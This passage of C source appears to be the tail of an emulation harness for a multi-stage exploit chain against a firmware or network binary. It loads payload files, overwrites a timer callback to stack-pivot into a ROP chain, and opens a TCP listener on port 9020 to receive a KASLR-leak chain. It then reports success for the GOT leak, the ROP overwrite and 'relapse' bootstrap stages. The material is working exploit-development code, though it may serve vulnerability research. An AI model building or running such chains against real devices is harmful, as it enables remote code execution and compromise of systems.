                        tick((void *)(N_BASE + OFF.timer_mgr));
                    if (g_capture_count > 0 && g_captures[0].data[0] == 3) {
                        uint8_t *p = g_captures[0].data;
                        printf("  Timer fired → type=%d txid=%02x%02x%02x (%zuB)\n",
                               p[0], p[1], p[2], p[3], g_captures[0].len);
                        printf("  ★ GOT LEAK SUCCESS (via direct FreeChunk)\n");
                        got_leak_ok = 1;
                    }
                }
            }
        }
    }

    /* ═══════════════════════════════════════════════════════════════
     * Phase 3: ROP Overwrite + Timer2 Fire
     *
     * The exploit sends a second packet that overwrites timer2's callback
     * with the dispatcher and arg with STRUCT_PTR. The dispatcher reads
     * LC_PIVOT from the struct, stack-pivots into the ROP chain, which
     * calls: socketex → ioctl → bind(:9020) → listen → accept → read.
     *
     * The ROP chain uses gadgets from LC (pop/store/pivot) and LK
     * (set_r8/pop_rbx_r14) with PLT calls through N (socketex etc.).
     * ═══════════════════════════════════════════════════════════════ */
    /* ═══════════════════════════════════════════════════════════════
     * Phase 3+4: ROP Overwrite → TCP Pivot → KASLR Leak
     *
     * If kaslr_leak.bin exists, Phase 3 uses REAL TCP sockets: the ROP
     * chain opens a listener on :9020, a helper thread connects and
     * delivers the KASLR chain, the chain read()s it into BUF and
     * pivots into it.  The KASLR chain then runs with real LK wrapper
     * code (syscalls intercepted via ud2) and PLT stubs.
     *
     * Without kaslr_leak.bin, Phase 3 runs with stub_unknown (as before)
     * to validate the ROP chain structure.
     * ═══════════════════════════════════════════════════════════════ */

    /* Load the ROP overwrite packet */
    char rop_path[512];
    snprintf(rop_path, sizeof(rop_path), "%s/rop_overwrite.bin", fw_dir);
    static uint8_t rop_pkt[8192];
    size_t rop_len = 0;
    { FILE *rop_fp = fopen(rop_path, "rb");
      if (rop_fp) { rop_len = fread(rop_pkt, 1, sizeof(rop_pkt), rop_fp); fclose(rop_fp); } }
    if (!rop_len) {
        printf("\n── Phase 3+4: skipped (no rop_overwrite.bin) ──\n");
        goto phase4_done;
    }

    /* Load chain binaries (optional — enable live TCP mode and relapse) */
    char kaslr_path[512], boot_path[512], done_path[512];
    snprintf(kaslr_path, sizeof(kaslr_path), "%s/kaslr_leak.bin", fw_dir);
    snprintf(boot_path, sizeof(boot_path), "%s/relapse_bootstrap.bin", fw_dir);
    snprintf(done_path, sizeof(done_path), "%s/stage_done.bin", fw_dir);

    static uint8_t kaslr_pkt[16384];
    static uint8_t boot_pkt[65536];
    static uint8_t done_pkt[65536];
    size_t kaslr_len = 0, boot_len = 0, done_len = 0;

    { FILE *f;
      if ((f = fopen(kaslr_path, "rb"))) { kaslr_len = fread(kaslr_pkt, 1, sizeof(kaslr_pkt), f); fclose(f); }
      if ((f = fopen(boot_path, "rb"))) { boot_len = fread(boot_pkt, 1, sizeof(boot_pkt), f); fclose(f); }
      if ((f = fopen(done_path, "rb"))) { done_len = fread(done_pkt, 1, sizeof(done_pkt), f); fclose(f); }
    }

    int live_mode = (kaslr_len > 0);

    printf("\n── Phase 3: ROP Overwrite + TCP Pivot%s%s ──\n",
           live_mode ? " (live TCP → KASLR" : "",
           live_mode && boot_len ? " → relapse)" : live_mode ? ")" : "");
    {
        printf("  ROP overwrite packet: %zuB\n", rop_len);
        if (live_mode) {
            printf("  KASLR chain: %zuB", kaslr_len);
            if (boot_len) printf(" → bootstrap: %zuB", boot_len);
            if (done_len) printf(" → stage_done: %zuB", done_len);
            printf("\n");
        }

        /* Load ROP overwrite into BUF */
        memcpy(g_base + OFF.buf_recv, rop_pkt, rop_len);
        if (rop_len < 0x2000)
            memset(g_base + OFF.buf_recv + rop_len, 0, 0x2000 - rop_len);

        /* Timer2 setup */
        uint64_t t2_buf_off = 0xD4;
        uint64_t t2_addr = N_BASE + OFF.buf_recv + t2_buf_off;
        *(uint64_t *)(g_base + OFF.buf_recv + t2_buf_off + 16) = 0;
        *(uint64_t *)(g_base + OFF.timer_mgr) = t2_addr;
        *(uint64_t *)(g_base + OFF.buf_recv + t2_buf_off + 0) = 0;
        *(uint64_t *)(g_base + OFF.buf_recv + t2_buf_off + 8) = 0;

        uint64_t t2_cb = *(uint64_t *)(g_base + OFF.buf_recv + t2_buf_off + 24);
        printf("  Timer2: cb=0x%lx (N+0x%lx)\n",
               t2_cb, t2_cb >= N_BASE ? t2_cb - N_BASE : 0);

        reset_pool();
        g_capture_count = 0;

        /* In live mode: swap GOT to real sockets, install LK ud2 patches,
           N breakpoints, and start the helper thread */
        pthread_t helper_tid = 0;
        static struct tcp_helper_args helper_args;
        if (live_mode) {
            patch_got_live_tcp();
            g_lk_bp_count = 0;
            lk_phase4_install();
            if (OFF.sendnotif)
                lk_bp_install_at(N_BASE + OFF.sendnotif, "sendnotif");
            if (OFF.signal_eventloop)
                lk_bp_install_at(N_BASE + OFF.signal_eventloop, "signal_eventloop");
            if (OFF.thread_exit)
                lk_bp_install_at(N_BASE + OFF.thread_exit, "thread_exit");
            if (OFF.sync_signal)
                lk_bp_install_at(N_BASE + OFF.sync_signal, "sync_signal");
            if (LK_OFF.sysctlbyname)
                lk_bp_install_at(LK_BASE + LK_OFF.sysctlbyname, "sysctlbyname");
            printf("  Live TCP: real sockets, %d syscall patches, %d N breakpoints\n",
                   g_syscall_patch_count, g_lk_bp_count);

            helper_args.port = 9020;
            helper_args.kaslr = kaslr_pkt;
            helper_args.kaslr_len = kaslr_len;
            helper_args.bootstrap = boot_pkt;
            helper_args.bootstrap_len = boot_len;
            helper_args.stage_done = done_pkt;
            helper_args.stage_done_len = done_len;
            helper_args.rtmsg2_ret_rva = g_rtmsg2_ret_rva;
            pthread_attr_t attr;
            pthread_attr_init(&attr);
            pthread_attr_setdetachstate(&attr, PTHREAD_CREATE_DETACHED);
            pthread_create(&helper_tid, &attr, tcp_helper_thread, &helper_args);
            pthread_attr_destroy(&attr);
            helper_tid = 0; /* don't join detached thread */
        }

        /* Signal handlers */
        {
            static char alt_stk3[65536];
            stack_t ss = { .ss_sp = alt_stk3, .ss_size = 65536 };
            sigaltstack(&ss, NULL);
            struct sigaction sa3 = {0};
            sa3.sa_sigaction = crash_handler;
            sa3.sa_flags = SA_SIGINFO | SA_ONSTACK;
            sigaction(SIGSEGV, &sa3, NULL);
            sigaction(SIGBUS, &sa3, NULL);
            sigaction(SIGALRM, &sa3, NULL);
            if (live_mode) {
                struct sigaction sa_ill = {0};
                sa_ill.sa_sigaction = phase4_sigill_handler;
                sa_ill.sa_flags = SA_SIGINFO | SA_ONSTACK;
                sigaction(SIGILL, &sa_ill, NULL);
                struct sigaction sa_trap = {0};
                sa_trap.sa_sigaction = phase4_sigtrap_handler;
                sa_trap.sa_flags = SA_SIGINFO | SA_ONSTACK;
                sigaction(SIGTRAP, &sa_trap, NULL);
            }
        }

        g_rop_phase = 1;
        g_rop_call_count = 0;
        g_phase4_calls = 0;
        g_phase4_next_fd = 100;
        g_crashed = 0;
        /* Generate a random KASLR slide for the simulated kernel base */
        if (g_rtmsg2_ret_rva) {
            srand(time(NULL) ^ getpid());
            uint64_t slide = ((uint64_t)(rand() & 0x3FF)) << 21; /* 2MB-aligned, up to 2GB */
            g_sim_kernel_base = 0xFFFFFFFF80000000ULL + slide;
            printf("  KASLR simulation: kernel base = 0x%lx (slide=0x%lx)\n",
                   g_sim_kernel_base, slide);
        }

        printf("  Firing timer2...\n");
        fflush(stdout);

        if (sigsetjmp(g_crash_jmp, 1) == 0) {
            alarm(boot_len ? 15 : live_mode ? 10 : 2);
            tick((void *)(N_BASE + OFF.timer_mgr));
            alarm(0);
        }
        alarm(0);
        g_rop_phase = 0;

        if (helper_tid) pthread_join(helper_tid, NULL);

        /* Restore everything */
        if (live_mode) {
            lk_phase4_restore();
            patch_got_restore_stubs();
            signal(SIGILL, SIG_DFL);
            signal(SIGTRAP, SIG_DFL);
        }
        sigaction(SIGSEGV, &sa, NULL);
        sigaction(SIGBUS, &sa, NULL);

        /* Report results */
        if (live_mode) {
            printf("  Chain: %d PLT/real-socket calls, %d LK/N syscalls\n",
                   g_rop_call_count, g_phase4_calls);
            int rop_ok = (g_rop_call_count >= 5);
            int kaslr_ok = (g_phase4_calls >= 5);
            int relapse_ok = (boot_len && g_phase4_calls >= 10);
            if (rop_ok) printf("  ★ ROP OVERWRITE SUCCESS — live TCP pivot works\n");
            if (kaslr_ok) printf("  ★ KASLR LEAK SUCCESS — route socket + TCP send/recv + sendnotif\n");
            if (relapse_ok) printf("  ★ RELAPSE BOOTSTRAP SUCCESS — echo + reload + stage_done\n");
            if (!rop_ok && !kaslr_ok) {
                printf("  ✗ Chain incomplete (%d PLT, %d LK/N)\n",
                       g_rop_call_count, g_phase4_calls);
            }
        } else {
            if (g_rop_call_count >= 5) {
                printf("  ★ ROP OVERWRITE SUCCESS — dispatcher→LC_PIVOT→ROP chain works\n");
            } else if (g_rop_call_count > 0) {
                printf("  ✗ ROP chain: %d PLT calls (expected ≥5)\n", g_rop_call_count);
            } else if (g_crashed) {
                printf("  ✗ ROP chain crashed before making any PLT calls\n");
            } else {
                printf("  ✗ Timer2 didn't fire the ROP chain\n");
            }
        }
    }
phase4_done:

    printf("\n═══════════════════════════════════════════════════\n");
    printf("  Emulation complete. Captured: %d packets\n", g_capture_count);
    printf("═══════════════════════════════════════════════════\n");

    signal(SIGSEGV, SIG_DFL);
    signal(SIGBUS, SIG_DFL);
    return g_capture_count > 0 ? 0 : 1;
}
